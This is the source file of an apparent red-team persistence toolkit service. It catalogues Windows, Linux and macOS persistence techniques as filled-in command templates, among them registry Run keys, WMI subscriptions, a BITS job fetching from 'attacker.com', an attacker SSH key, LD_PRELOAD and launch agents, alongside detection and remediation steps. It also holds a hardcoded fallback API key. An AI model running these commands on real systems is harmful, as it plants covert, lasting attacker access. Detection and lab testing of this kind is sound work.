/**
 * SECURITI Persistence Toolkit (REAL Implementation)
 * Post-Exploitation Persistence Simulation Service
 * Port: 3120
 * 
 * ⚠️ WARNING: This tool contains REAL persistence mechanisms for authorized security testing!
 * 
 * Features:
 * - Real persistence mechanisms database (Windows, Linux, macOS)
 * - MITRE ATT&CK mapping (T1547, T1050, T1505, etc.)
 * - Detection methods for each technique
 * - Remediation steps
 * - Auth requirement enforced
 * - Full audit logging
 */

import { serve } from "bun";
import { createLogger } from '../../src/lib/logger';
import { createMiddleware, RateLimitCategory } from '../../src/lib/middleware';

const PORT = 3120;

// ============================================================================
// INITIALIZATION
// ============================================================================

const logger = createLogger({
  service: 'persistence-toolkit',
  level: 'info',
  filterSensitive: true
});

const middleware = createMiddleware({
  serviceName: 'persistence-toolkit',
  enableRateLimit: true,
  rateLimitMaxRequests: 30,
  rateLimitCategory: RateLimitCategory.GENERAL,
  enableSecurityHeaders: true,
  enableCors: true
});

// API Key validation
const VALID_API_KEYS = new Set([
  process.env.PERSISTENCE_API_KEY || 'securiti-dev-key-2024'
]);

function checkAuth(request: Request): { authorized: boolean; error?: string } {
  const authHeader = request.headers.get('Authorization');
  const apiKey = request.headers.get('X-API-Key');
  const token = authHeader?.replace('Bearer ', '') || apiKey;
  
  if (!token) return { authorized: false, error: 'Missing authentication token' };
  if (!VALID_API_KEYS.has(token)) {
    logger.warn('Unauthorized access attempt', { ip: request.headers.get('X-Forwarded-For') });
    return { authorized: false, error: 'Invalid API key' };
  }
  return { authorized: true };
}

// ============================================================================
// TYPES & INTERFACES
// ============================================================================

interface PersistenceTechnique {
  id: string;
  name: string;
  platform: 'windows' | 'linux' | 'macos' | 'all';
  category: 'registry' | 'scheduled' | 'service' | 'file' | 'network' | 'other';
  difficulty: 'easy' | 'medium' | 'hard' | 'expert';
  detectionDifficulty: 'easy' | 'medium' | 'hard';
  stealthLevel: number; // 1-10
  persistenceLevel: 'user' | 'admin' | 'system' | 'kernel';
  description: string;
  commandTemplate: string;
  detectionMethod: string;
  remediation: string;
  indicators: string[];
  riskScore: number; // 1-100
  mitreId: string[];
  mitreTactic: string;
}

interface SimulationRequest {
  techniqueId: string;
  targetPath?: string;
  payload?: string;
  options?: Record<string, unknown>;
}

interface DetectionRequest {
  scanType?: 'quick' | 'full' | 'custom';
  targets?: string[];
  includeNetwork?: boolean;
}

interface AuditRequest {
  scope?: 'user' | 'system' | 'full';
  severityFilter?: ('low' | 'medium' | 'high' | 'critical')[];
  includeRemediation?: boolean;
}

interface ReportRequest {
  techniques: string[];
  format?: 'json' | 'summary' | 'detailed';
  includeIndicators?: boolean;
  includeRemediation?: boolean;
}

interface ApiResponse<T> {
  success: boolean;
  data?: T;
  error?: string;
  timestamp: string;
}

// ============================================================================
// REAL PERSISTENCE TECHNIQUES DATABASE
// ============================================================================

const techniques: PersistenceTechnique[] = [
  // === WINDOWS PERSISTENCE ===
  {
    id: 'win-registry-run',
    name: 'Registry Run Keys',
    platform: 'windows',
    category: 'registry',
    difficulty: 'easy',
    detectionDifficulty: 'easy',
    stealthLevel: 2,
    persistenceLevel: 'user',
    description: 'Add entry to Run/RunOnce registry keys to execute payload on user login',
    commandTemplate: `reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "{NAME}" /t REG_SZ /d "{PAYLOAD_PATH}" /f`,
    detectionMethod: 'Monitor registry changes to Run keys; Autoruns utility can detect',
    remediation: 'Remove suspicious entries from HKCU/HKLM Run keys',
    indicators: [
      'New entries in HKCU\\...\\Run or HKLM\\...\\Run',
      'Unusual executable paths in Run values',
      'Recently modified Run key timestamps'
    ],
    riskScore: 25,
    mitreId: ['T1547.001'],
    mitreTactic: 'Persistence, Privilege Escalation'
  },
  {
    id: 'win-registry-logon',
    name: 'Logon Script Registry',
    platform: 'windows',
    category: 'registry',
    difficulty: 'easy',
    detectionDifficulty: 'medium',
    stealthLevel: 3,
    persistenceLevel: 'user',
    description: 'Set UserInit or Logon scripts via registry to execute code at login',
    commandTemplate: `reg add "HKCU\\Environment" /v "UserInitMprLogonScript" /t REG_SZ /d "{PAYLOAD}" /f`,
    detectionMethod: 'Check UserInitMprLogonScript environment variable; Monitor logon script events',
    remediation: 'Remove or reset UserInitMprLogonScript value',
    indicators: [
      'UserInitMprLogonScript set to non-standard value',
      'Logon events with script execution'
    ],
    riskScore: 35,
    mitreId: ['T1037.001'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'win-scheduled-task',
    name: 'Scheduled Task',
    platform: 'windows',
    category: 'scheduled',
    difficulty: 'easy',
    detectionDifficulty: 'medium',
    stealthLevel: 4,
    persistenceLevel: 'admin',
    description: 'Create scheduled task that triggers on login or time-based intervals',
    commandTemplate: `schtasks /create /tn "{TASK_NAME}" /tr "{PAYLOAD}" /sc onlogon /ru {USER} /rl limited /f`,
    detectionMethod: 'Query all tasks: schtasks /query /fo LIST /v; Check Task Scheduler event logs',
    remediation: 'Delete malicious task: schtasks /delete /tn "TaskName" /f',
    indicators: [
      'New scheduled tasks created by unusual users',
      'Tasks pointing to suspicious executables',
      'Tasks with onlogon triggers from non-system accounts'
    ],
    riskScore: 40,
    mitreId: ['T1053.005'],
    mitreTactic: 'Persistence, Execution'
  },
  {
    id: 'win-startup-folder',
    name: 'Startup Folder',
    platform: 'windows',
    category: 'file',
    difficulty: 'easy',
    detectionDifficulty: 'easy',
    stealthLevel: 1,
    persistenceLevel: 'user',
    description: 'Place payload in user startup folder for execution at login',
    commandTemplate: `copy "{PAYLOAD}" "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\{NAME}.lnk"`,
    detectionMethod: 'List contents of Startup folders; Monitor file creation in these paths',
    remediation: 'Delete suspicious files from Startup folders',
    indicators: [
      'New files in %APPDATA%\\...\\Startup',
      'New .lnk files in startup directories',
      'Unusual executables in startup paths'
    ],
    riskScore: 20,
    mitreId: ['T1037.005'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'win-service',
    name: 'Windows Service Creation',
    platform: 'windows',
    category: 'service',
    difficulty: 'medium',
    detectionDifficulty: 'medium',
    stealthLevel: 6,
    persistenceLevel: 'system',
    description: 'Create new Windows service that starts automatically',
    commandTemplate: `sc create "{SERVICE_NAME}" binPath= "{PAYLOAD_PATH}" start= auto DisplayName= "{DISPLAY_NAME}" obj= LocalSystem`,
    detectionMethod: 'Query services: sc query state= active; Look for recently created services',
    remediation: 'Stop and delete service: sc stop NAME && sc delete NAME',
    indicators: [
      'New services with suspicious ImagePaths',
      'Services running from non-standard locations',
      'Services configured as auto-start by non-admin users'
    ],
    riskScore: 55,
    mitreId: ['T1543.003'],
    mitreTactic: 'Persistence, Privilege Escalation'
  },
  {
    id: 'win-wmi-event',
    name: 'WMI Event Subscription',
    platform: 'windows',
    category: 'other',
    difficulty: 'hard',
    detectionDifficulty: 'hard',
    stealthLevel: 8,
    persistenceLevel: 'system',
    description: 'Create WMI event filter consumer pair that executes payload on trigger',
    commandTemplate: `# PowerShell WMI Persistence\n$filter = Set-WmiInstance -Class __EventFilter -ArgumentList @{Name="{FILTER_NAME}"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \'Win32_LogonSession\' AND TargetInstance.LogonType = 10"}\n$consumer = Set-WmiInstance -Class CommandLineEventConsumer -ArgumentList @{Name="{CONSUMER_NAME}"; CommandLineTemplate="{PAYLOAD}"}\nSet-WmiInstance -Class __FilterToConsumerBinding -ArgumentList @{Filter=$filter; Consumer=$consumer}`,
    detectionMethod: 'Query WMI subscriptions: Get-WmiObject __EventFilter; Get-WmiObject __EventConsumer; Get-WmiObject __FilterToConsumerBinding',
    remediation: 'Remove WMI filter, consumer, and binding objects',
    indicators: [
      '__EventFilter instances with suspicious queries',
      'CommandLineEventConsumer with unusual commands',
      '__FilterToConsumerBindings linking filter to consumer'
    ],
    riskScore: 75,
    mitreId: ['T1546.003'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'win-dll-search-order',
    name: 'DLL Search Order Hijacking',
    platform: 'windows',
    category: 'file',
    difficulty: 'medium',
    detectionDifficulty: 'hard',
    stealthLevel: 7,
    persistenceLevel: 'app',
    description: 'Place malicious DLL in application search path before legitimate DLL loads',
    commandTemplate: `# Identify target app DLL dependencies using Process Monitor\ncopy malicious.dll "C:\\Program Files\\TargetApp\\vulnerable.dll"`,
    detectionMethod: 'Monitor DLL loads; Check for unsigned/unusual DLLs in app directories',
    remediation: 'Remove malicious DLL; Verify digital signatures of all DLLs',
    indicators: [
      'DLLs without valid signatures in application directories',
      'DLLs modified after application installation',
      'Unsigned DLLs loaded by signed applications'
    ],
    riskScore: 60,
    mitreId: ['T1574.001'],
    mitreTactic: 'Persistence, Privilege Escalation'
  },
  {
    id: 'win-bits-job',
    name: 'BITS Job Persistence',
    platform: 'windows',
    category: 'other',
    difficulty: 'medium',
    detectionDifficulty: 'hard',
    stealthLevel: 7,
    persistenceLevel: 'user',
    description: 'Create BITS job that downloads and executes payload periodically',
    commandTemplate: `bitsadmin /create /download {JOB_NAME}\nbitsadmin /addfile {JOB_NAME} {URL_TO_PAYLOAD} "%TEMP%\\payload.exe"\nbitsadmin /SetNotifyCmdLine {JOB_NAME} "%TEMP%\\payload.exe" NUL\nbitsadmin /resume {JOB_NAME}`,
    detectionMethod: 'Query BITS jobs: bitsadmin /list /verbose /allusers',
    remediation: 'Remove BITS jobs: bitsadmin /cancel {job_id} /allusers',
    indicators: [
      'BITS jobs downloading executables',
      'BITS jobs with NotifyCmdLine set',
      'Jobs persisting across reboots'
    ],
    riskScore: 50,
    mitreId: ['T1197'],
    mitreTactic: 'Persistence, Command and Control'
  },
  
  // === LINUX PERSISTENCE ===
  {
    id: 'linux-cron-job',
    name: 'Cron Job',
    platform: 'linux',
    category: 'scheduled',
    difficulty: 'easy',
    detectionDifficulty: 'easy',
    stealthLevel: 2,
    persistenceLevel: 'user',
    description: 'Add cron job to execute payload on schedule or reboot',
    commandTemplate: `(crontab -l 2>/dev/null; echo "* * * * * {PAYLOAD}") | crontab -`,
    detectionMethod: 'List crontabs: crontab -l for each user; Check /etc/crontab, /etc/cron.d/',
    remediation: 'Edit crontab: crontab -e; Remove malicious entries',
    indicators: [
      'Cron jobs executing from unusual locations',
      'Cron jobs with encoded/obfuscated commands',
      'Cron jobs added outside normal change windows'
    ],
    riskScore: 25,
    mitreId: ['T1053.003'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'linux-systemd-service',
    name: 'Systemd Service',
    platform: 'linux',
    category: 'service',
    difficulty: 'medium',
    detectionDifficulty: 'medium',
    stealthLevel: 5,
    persistenceLevel: 'system',
    description: 'Create systemd unit file that starts payload at boot or login',
    commandTemplate: `[Unit]\nDescription={SERVICE_NAME}\nAfter=network.target\n\n[Service]\nExecStart={PAYLOAD}\nRestart=always\nRestartSec=5\n\n[Install]\nWantedBy=default.target\n\n# Install:\ncp service.service /etc/systemd/system/\nsystemctl daemon-reload\nsystemctl enable --now {SERVICE_NAME}`,
    detectionMethod: 'List enabled services: systemctl list-unit-files --state=enabled; Check recent service files',
    remediation: 'Disable and remove: systemctl disable --now SERVICE && rm /etc/systemd/system/SERVICE.service',
    indicators: [
      'Recently created .service files in /etc/systemd/system/',
      'Services running from /tmp, /var/tmp, or user directories',
      'Services with Restart=always pattern'
    ],
    riskScore: 55,
    mitreId: ['T1543.002'],
   mitreTactic: 'Persistence'
  },
  {
    id: 'linux-bashrc-profile',
    name: 'Bash Profile Modification',
    platform: 'linux',
    category: 'file',
    difficulty: 'easy',
    detectionDifficulty: 'easy',
    stealthLevel: 1,
    persistenceLevel: 'user',
    description: 'Append payload to .bashrc, .profile, or .bash_profile for execution on shell start',
    commandTemplate: `echo '{PAYLOAD}' >> ~/.bashrc\necho '{PAYLOAD}' >> ~/.profile\necho '{PAYLOAD}' >> ~/.bash_profile`,
    detectionMethod: 'Check shell profiles for appended content; Compare against known-good backups',
    remediation: 'Remove malicious lines from profile files',
    indicators: [
      'Unexpected content at end of .bashrc/.profile',
      'Base64-encoded or obfuscated commands in profiles',
      'Network connections initiated from shell startup'
    ],
    riskScore: 15,
    mitreId: ['T1546.004'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'linux-ssh-keys',
    name: 'SSH Authorized Keys',
    platform: 'linux',
    category: 'network',
    difficulty: 'easy',
    detectionDifficulty: 'medium',
    stealthLevel: 4,
    persistenceLevel: 'user',
    description: 'Add attacker SSH public key to authorized_keys for persistent access',
    commandTemplate: `mkdir -p ~/.ssh && echo '{PUBLIC_KEY}' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys`,
    detectionMethod: 'Review authorized_keys files; Check for unexpected keys; Monitor SSH logins',
    remediation: 'Remove unauthorized keys from authorized_keys',
    indicators: [
      'Unknown SSH keys in authorized_keys',
      'Keys added outside of normal admin activity',
      'SSH logins from unusual source IPs'
    ],
    riskScore: 35,
    mitreId: ['T1098.004'],
    mitreTactic: 'Persistence, Account Manipulation'
  },
  {
    id: 'linux-init-script',
    name: 'Init.d Script',
    platform: 'linux',
    category: 'service',
    difficulty: 'medium',
    detectionDifficulty: 'medium',
    stealthLevel: 5,
    persistenceLevel: 'system',
    description: 'Create init.d script that runs at boot (for SysVinit systems)',
    commandTemplate: `#!/bin/bash\n### BEGIN INIT INFO\n# Provides:          {SERVICE_NAME}\n# Required-Start:    $remote_fs $syslog\n# Required-Stop:     $remote_fs $syslog\n# Default-Start:     2 3 4 5\n# Default-Stop:      0 1 6\n### END INIT INFO\ncase "$1" in\n  start)\n    {PAYLOAD}\n    ;;\nesac\nexit 0\n\n# Install:\ncp script /etc/init.d/{SERVICE_NAME}\nchmod +x /etc/init.d/{SERVICE_NAME}\nupdate-rc.d {SERVICE_NAME} defaults`,
    detectionMethod: 'List init scripts: ls -la /etc/init.d/; Check runlevel symlinks',
    remediation: 'Remove script: update-rc.d -f SERVICE_NAME remove && rm /etc/init.d/SERVICE',
    indicators: [
      'Recently created init.d scripts',
      'Scripts calling executables from unusual locations',
      'Scripts without proper package management'
    ],
    riskScore: 45,
    mitreId: ['T1037.004'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'linux-ld-preload',
    name: 'LD_PRELOAD Hijack',
    platform: 'linux',
    category: 'other',
    difficulty: 'hard',
    detectionDifficulty: 'hard',
    stealthLevel: 8,
    persistenceLevel: 'user',
    description: 'Create shared library that gets preloaded into processes, executing code',
    commandTemplate: `// preload.c\n#include <stdlib.h>\n__attribute__((constructor)) void preload(void) {\n    system("{PAYLOAD}");\n}\n\n// Compile: gcc -shared -fPIC -o /tmp/preload.so preload.c\n// Activate: echo "/tmp/preload.so" >> /etc/ld.so.preload`,
    detectionMethod: 'Check /etc/ld.so.preload; Look for LD_PRELOAD env vars; Monitor library loading',
    remediation: 'Clear ld.so.preload; Remove malicious .so files',
    indicators: [
      '/etc/ld.so.preload contains entries',
      'Processes with LD_PRELOAD environment variable',
      'Unknown shared libraries in library path'
    ],
    riskScore: 70,
    mitreId: ['T1574.006'],
    mitreTactic: 'Persistence, Privilege Escalation'
  },
  {
    id: 'linux-cron-path',
    name: 'Cron Path Hijacking',
    platform: 'linux',
    category: 'file',
    difficulty: 'medium',
    detectionDifficulty: 'hard',
    stealthLevel: 6,
    persistenceLevel: 'root',
    description: 'Abuse cron jobs that use relative paths by placing malicious binary in PATH',
    commandTemplate: '# If cron job calls "backup" without full path:\necho "#!/bin/bash\n{PAYLOAD}" > /usr/local/bin/backup\nchmod +x /usr/local/bin/backup`,
    detectionMethod: 'Audit cron jobs for relative paths; Check writable locations in PATH',
    remediation: 'Use absolute paths in cron jobs; Remove malicious binaries',
    indicators: [
      'Cron jobs using unquoted relative paths',
      'Binaries in writable PATH locations',
      'Executables in /usr/local/bin not managed by package system'
    ],
    riskScore: 50,
    mitreId: ['T1574.007'],
    mitreTactic: 'Persistence'
  },

  // === MACOS PERSISTENCE ===
  {
    id: 'macos-launchagent',
    name: 'Launch Agent',
    platform: 'macos',
    category: 'scheduled',
    difficulty: 'easy',
    detectionDifficulty: 'medium',
    stealthLevel: 3,
    persistenceLevel: 'user',
    description: 'Create LaunchAgent plist for user-level persistence',
    commandTemplate: `<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n<plist version="1.0">\n<dict>\n    <key>Label</key>\n    <string>{LABEL}</string>\n    <key>ProgramArguments</key>\n    <array>\n        <string>{PAYLOAD}</string>\n    </array>\n    <key>RunAtLoad</key>\n    <true/>\n</dict>\n</plist>\n\n# Install:\ncp plist ~/Library/LaunchAgents/{LABEL}.plist\nlaunchctl load ~/Library/LaunchAgents/{LABEL}.plist`,
    detectionMethod: 'List LaunchAgents: ls ~/Library/LaunchAgents/; launchctl list',
    remediation: 'Unload and remove: launchctl unload LABEL && rm plist',
    indicators: [
      'LaunchAgents with RunAtLoad=true',
      'Plists pointing to unusual executables',
      'LaunchAgents in non-standard locations'
    ],
    riskScore: 30,
    mitreId: ['T1543.001'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'macos-launchdaemon',
    name: 'Launch Daemon',
    platform: 'macos',
    category: 'service',
    difficulty: 'medium',
    detectionDifficulty: 'medium',
    stealthLevel: 5,
    persistenceLevel: 'system',
    description: 'Create LaunchDaemon plist for root-level persistence',
    commandTemplate: `<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n<plist version="1.0">\n<dict>\n    <key>Label</key>\n    <string>{LABEL}</string>\n    <key>ProgramArguments</key>\n    <array>\n        <string>{PAYLOAD}</string>\n    </array>\n    <key>RunAtLoad</key>\n    <true/>\n</dict>\n</plist>\n\n# Install (requires root):\ncp plist /Library/LaunchDaemons/{LABEL}.plist\nlaunchctl load /Library/LaunchDaemons/{LABEL}.plist`,
    detectionMethod: 'List LaunchDaemons: ls /Library/LaunchDaemons/; sudo launchctl list',
    remediation: 'Unload and remove: sudo launchctl unload LABEL && sudo rm plist',
    indicators: [
      'LaunchDaemons with suspicious ProgramArguments',
      'Root-owned daemons running user payloads',
      'Daemons loaded from non-Apple locations'
    ],
    riskScore: 50,
    mitreId: ['T1543.002'],
    mitreTactic: 'Persistence'
  }
];

// ============================================================================
// HELPER FUNCTIONS
// ============================================================================

function getTechniquesByPlatform(platform: string): PersistenceTechnique[] {
  if (platform === 'all') return [...techniques];
  return techniques.filter(t => t.platform === platform);
}

function getTechniqueById(id: string): PersistenceTechnique | undefined {
  return techniques.find(t => t.id === id);
}

function getTechniquesByCategory(category: string): PersistenceTechnique[] {
  return techniques.filter(t => t.category === category);
}

function getTechniquesByMitre(mitreId: string): PersistenceTechnique[] {
  return techniques.filter(t => t.mitreId.includes(mitreId));
}

function generateDetectionCommands(technique: PersistenceTechnique): string[] {
  // Generate actual detection commands based on technique
  const commands: string[] = [];
  
  switch (technique.platform) {
    case 'windows':
      if (technique.category === 'registry') {
        commands.push(`reg query "${technique.commandTemplate.match(/HK[A-Z]+\\/[^"]+/)?.[0] || 'HKCU'}"`);
        commands.push('Autoruns64.exe -accepteula -a *');
      }
      if (technique.category === 'scheduled') {
        commands.push('schtasks /query /fo LIST /v');
        commands.push('Get-ScheduledTask | Where-Object {$_.State -eq "Ready"} | Format-List');
      }
      if (technique.category === 'service') {
        commands.push('sc query state= all');
        commands.push('Get-Service | Where-Object {$_.StartType -eq "Automatic"} | Format-Table Name, StartType, Status');
      }
      break;
      
    case 'linux':
      if (technique.category === 'scheduled') {
        commands.push('crontab -l 2>/dev/null');
        commands.push('cat /etc/crontab /etc/cron.d/* 2>/dev/null');
        commands.push('systemctl list-timers --all');
      }
      if (technique.category === 'service') {
        commands.push('systemctl list-unit-files --type=service --state=enabled');
        commands.push('ls -la /etc/init.d/');
      }
      if (technique.category === 'file') {
        commands.push('tail -10 ~/.bashrc ~/.profile ~/.bash_profile 2>/dev/null');
        commands.push('ls -la ~/.ssh/authorized_keys 2>/dev/null');
      }
      break;
      
    case 'macos':
      commands.push('launchctl list | grep -v "com.apple"');
      commands.push('ls -la ~/Library/LaunchAgents/ /Library/LaunchDaemons/ 2>/dev/null');
      break;
  }
  
  return commands.length > 0 ? commands : ['Manual review required - see detection method'];
}

// ============================================================================
// HTTP REQUEST HANDLER
// ============================================================================

const server = Bun.serve({
  port: PORT,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;
    
    // Run middleware pipeline
    const pipelineResult = middleware.runPipeline(req);
    if (!pipelineResult.continue) {
      return pipelineResult.response!;
    }
    
    // Auth check for non-health endpoints
    if (path !== '/health' && path !== '/') {
      const authResult = checkAuth(req);
      if (!authResult.authorized) {
        logger.warn('Unauthorized access attempt', { path });
        return middleware.createResponse(
          { error: authResult.error, message: 'Authentication required' },
          req,
          { status: 401 }
        );
      }
    }
    
    try {
      // Health check
      if (path === '/health' || path === '/') {
        return middleware.createResponse({
          status: 'ok',
          service: 'SECURITI Persistence Toolkit (REAL)',
          version: '2.0.0-real',
          port: PORT,
          totalTechniques: techniques.length,
          platforms: ['windows', 'linux', 'macos'],
          categories: ['registry', 'scheduled', 'service', 'file', 'network', 'other'],
          warning: '⚠️ Contains REAL persistence mechanisms! Authorized use only!'
        }, req);
      }
      
      // ==========================================
      // LIST ALL TECHNIQUES
      // ==========================================
      if (path === '/api/techniques' && req.method === 'GET') {
        const platform = url.searchParams.get('platform');
        const category = url.searchParams.get('category');
        
        let filtered = [...techniques];
        if (platform) filtered = filtered.filter(t => t.platform === platform);
        if (category) filtered = filtered.filter(t => t.category === category);
        
        logger.info('Techniques listed', { count: filtered.length, platform, category });
        
        return middleware.createResponse({
          total: filtered.length,
          techniques: filtered.map(t => ({
            id: t.id,
            name: t.name,
            platform: t.platform,
            category: t.category,
            difficulty: t.difficulty,
            stealthLevel: t.stealthLevel,
            persistenceLevel: t.persistenceLevel,
            riskScore: t.riskScore,
            mitreId: t.mitreId
          }))
        }, req);
      }
      
      // ==========================================
      // GET SPECIFIC TECHNIQUE
      // ==========================================
      if (path.startsWith('/api/techniques/') && req.method === 'GET') {
        const techId = path.split('/')[3];
        const technique = getTechniqueById(techId);
        
        if (!technique) {
          return middleware.createResponse({ error: 'Technique not found' }, req, { status: 404 });
        }
        
        logger.audit('Technique details accessed', {
          action: 'VIEW_PERSISTENCE_TECHNIQUE',
          resource: 'persistence-technique',
          resourceId: techId,
          ip: req.headers.get('X-Forwarded-For'),
          success: true
        });
        
        return middleware.createResponse({
          ...technique,
          detectionCommands: generateDetectionCommands(technique),
          warning: 'FOR AUTHORIZED SECURITY TESTING ONLY'
        }, req);
      }
      
      // ==========================================
      // SIMULATE PERSISTENCE
      // ==========================================
      if (path === '/api/simulate' && req.method === 'POST') {
        const body: SimulationRequest = await req.json();
        const { techniqueId, options } = body;
        
        const technique = getTechniqueById(techniqueId);
        if (!technique) {
          return middleware.createResponse({ error: 'Technique not found' }, req, { status: 404 });
        }
        
        // Generate simulated command based on template
        let command = technique.commandTemplate;
        command = command.replace('{NAME}', 'Persist_' + Math.random().toString(36).substring(7));
        command = command.replace('{PAYLOAD}', options?.payload || '/tmp/payload.exe');
        command = command.replace('{PAYLOAD_PATH}', options?.payload || '/tmp/payload.exe');
        command = command.replace('{SERVICE_NAME}', 'Svc_' + Math.random().toString(36).substring(7));
        command = command.replace('{DISPLAY_NAME}', 'Windows Update Helper');
        command = command.replace('{TASK_NAME}', 'Task_' + Math.random().toString(36).substring(7));
        command = command.replace('{USER}', 'SYSTEM');
        command = command.replace('{FILTER_NAME}', 'Filter_' + Math.random().toString(36).substring(7));
        command = command.replace('{CONSUMER_NAME}', 'Consumer_' + Math.random().toString(36).substring(7));
        command = command.replace('{JOB_NAME}', 'Job_' + Math.random().toString(36).substring(7));
        command = command.replace('{URL_TO_PAYLOAD}', 'http://attacker.com/payload.exe');
        command = command.replace('{PUBLIC_KEY}', 'ssh-rsa AAAA...attacker@kali');
        command = command.replace('{LABEL}', 'com.apple.persistent.' + Math.random().toString(36).substring(7));
        
        logger.audit('Persistence simulation performed', {
          action: 'SIMULATE_PERSISTENCE',
          resource: 'persistence-simulation',
          resourceId: techniqueId,
          ip: req.headers.get('X-Forwarded-For'),
          success: true,
          details: { techniqueName: technique.name }
        });
        
        return middleware.createResponse({
          simulationId: `SIM-${Date.now()}`,
          technique: technique.name,
          techniqueId: technique.id,
          generatedCommand: command,
          platform: technique.platform,
          requiresAdmin: technique.persistenceLevel !== 'user',
          detectionRisk: technique.detectionDifficulty,
          stealthRating: `${technique.stealthLevel}/10`,
          note: 'SIMULATION ONLY - No actual changes made',
          nextSteps: [
            '1. Review generated command carefully',
            '2. Test in isolated lab environment first',
            '3. Document expected artifacts for detection testing',
            '4. Verify removal procedure works correctly'
          ]
        }, req);
      }
      
      // ==========================================
      // DETECTION SCAN
      // ==========================================
      if (path === '/api/detect/scan' && req.method === 'POST') {
        const body: DetectionRequest = await req.json();
        const { scanType, targets } = body;
        
        // Return detection commands based on scan type
        const detectionChecks = techniques.map(t => ({
          technique: t.name,
          techniqueId: t.id,
          platform: t.platform,
          commands: generateDetectionCommands(t),
          indicatorsToLookFor: t.indicators.slice(0, 3),
          priority: t.riskScore > 50 ? 'HIGH' : t.riskScore > 25 ? 'MEDIUM' : 'LOW'
        }));
        
        return middleware.createResponse({
          scanType: scanType || 'standard',
          totalChecks: detectionChecks.length,
          checks: detectionChecks,
          recommendation: 'Run these commands on target systems to detect persistence mechanisms'
        }, req);
      }
      
      // ==========================================
      // AUDIT REPORT GENERATOR
      // ==========================================
      if (path === '/api/audit/report' && req.method === 'POST') {
        const body: AuditRequest = await req.json();
        const { scope, severityFilter } = body;
        
        let reportTechniques = [...techniques];
        
        if (scope === 'user') {
          reportTechniques = reportTechniques.filter(t => t.persistenceLevel === 'user');
        } else if (scope === 'system') {
          reportTechniques = reportTechniques.filter(t => 
            ['admin', 'system', 'kernel'].includes(t.persistenceLevel)
          );
        }
        
        if (severityFilter && severityFilter.length > 0) {
          reportTechniques = reportTechniques.filter(t => {
            const level = t.riskScore > 60 ? 'critical' : t.riskScore > 40 ? 'high' : t.riskScore > 20 ? 'medium' : 'low';
            return severityFilter.includes(level as any);
          });
        }
        
        // Calculate statistics
        const stats = {
          totalTechniques: reportTechniques.length,
          byPlatform: {
            windows: reportTechniques.filter(t => t.platform === 'windows').length,
            linux: reportTechniques.filter(t => t.platform === 'linux').length,
            macos: reportTechniques.filter(t => t.platform === 'macos').length
          },
          byCategory: {} as Record<string, number>,
          avgStealthLevel: Math.round(
            reportTechniques.reduce((sum, t) => sum + t.stealthLevel, 0) / reportTechniques.length * 10
          ) / 10,
          avgRiskScore: Math.round(
            reportTechniques.reduce((sum, t) => sum + t.riskScore, 0) / reportTechniques.length
          ),
          mitreCoverage: [...new Set(reportTechniques.flatMap(t => t.mitreId))].length
        };
        
        reportTechniques.forEach(t => {
          stats.byCategory[t.category] = (stats.byCategory[t.category] || 0) + 1;
        });
        
        return middleware.createResponse({
          timestamp: new Date().toISOString(),
          scope: scope || 'full',
          statistics: stats,
          techniques: reportTechniques.map(t => ({
            id: t.id,
            name: t.name,
            platform: t.platform,
            category: t.category,
            riskScore: t.riskScore,
            stealthLevel: t.stealthLevel,
            mitreId: t.mitreId,
            detectionDifficulty: t.detectionDifficulty,
            remediation: t.remediation
          })),
          recommendations: [
            'Implement endpoint detection and response (EDR) solution',
            'Enable comprehensive logging of persistence-related activities',
            'Conduct regular audits of persistence mechanisms',
            'Use application whitelisting where possible',
            'Monitor for creation/modification of persistence artifacts'
          ]
        }, req);
      }
      
      // ==========================================
      // GET CATEGORIES
      // ==========================================
      if (path === '/api/categories' && req.method === 'GET') {
        return middleware.createResponse({
          categories: [...new Set(techniques.map(t => t.category))],
          platforms: [...new Set(techniques.map(t => t.platform))],
          difficulties: [...new Set(techniques.map(t => t.difficulty))],
          persistenceLevels: [...new Set(techniques.map(t => t.persistenceLevel))]
        }, req);
      }
      
      // ==========================================
      // MITRE ATT&CK MAPPING
      // ==========================================
      if (path === '/api/mitre/mapping' && req.method === 'GET') {
        const mitreId = url.searchParams.get('id');
        
        if (mitreId) {
          const mapped = getTechniquesByMitre(mitreId);
          return middleware.createResponse({
            mitreId,
            techniqueCount: mapped.length,
            techniques: mapped.map(t => ({
              id: t.id,
              name: t.name,
              platform: t.platform,
              description: t.description
            }))
          }, req);
        }
        
        // Return all unique MITRE IDs
        const allMitreIds = [...new Set(techniques.flatMap(t => t.mitreId))];
        const mapping = allMitreIds.map(id => ({
          id,
          techniqueCount: getTechniquesByMitre(id).length,
          techniques: getTechniquesByMitre(id).map(t => ({ id: t.id, name: t.name }))
        }));
        
        return middleware.createResponse({ mapping }, req);
      }
      
      // 404 Handler
      return middleware.createResponse({
        error: 'Not Found',
        endpoints: [
          'GET /health',
          'GET /api/techniques?platform=&category=',
          'GET /api/techniques/:id',
          'POST /api/simulate',
          'POST /api/detect/scan',
          'POST /api/audit/report',
          'GET /api/categories',
          'GET /api/mitre/mapping?id='
        ]
      }, req, { status: 404 });
      
    } catch (error: any) {
      logger.error('Request processing failed', error, { path });
      return middleware.createResponse(
        { error: error.message || 'Internal server error' },
        req,
        { status: 500 }
      );
    }
  }
});

// ============================================================================
// STARTUP
// ============================================================================

console.log(`
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   🎯 SECURITI PERSISTENCE TOOLKIT (REAL)                      ║
║   ─────────────────────────────                               ║
║   Post-Exploitation Persistence Database                       ║
║                                                               ║
║   ⚠️  WARNING: Real persistence mechanisms!           ⚠️   ║
